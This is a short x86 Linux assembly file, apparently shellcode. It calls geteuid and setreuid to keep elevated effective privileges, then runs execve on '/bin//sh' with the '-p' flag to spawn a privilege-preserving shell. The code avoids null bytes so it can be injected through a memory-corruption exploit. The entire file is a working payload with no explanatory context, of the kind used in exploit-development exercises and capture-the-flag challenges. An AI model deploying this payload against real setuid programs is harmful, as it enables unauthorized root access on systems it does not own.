section .text
global _start

_start:
	; geteuid() syscall, eax contains euid at the end
	mov al, 49
	int 0x80
	
	;setreuid(geuid(),geteuid()) syscall
	mov ebx, eax
	mov ecx, eax
	xor eax, eax
	mov al, 70
	int 0x80
	
	;spawn sh shell
	xor eax, eax
	push eax
	push 0x68732f2f
	push 0x6e69622f
	mov ebx, esp
	push eax
	push word 0x702d
	mov esi, esp
	push eax
	push esi
	push ebx
	mov ecx, esp
	xor edx, edx
	mov al, 0x0b
	int 0x80
	
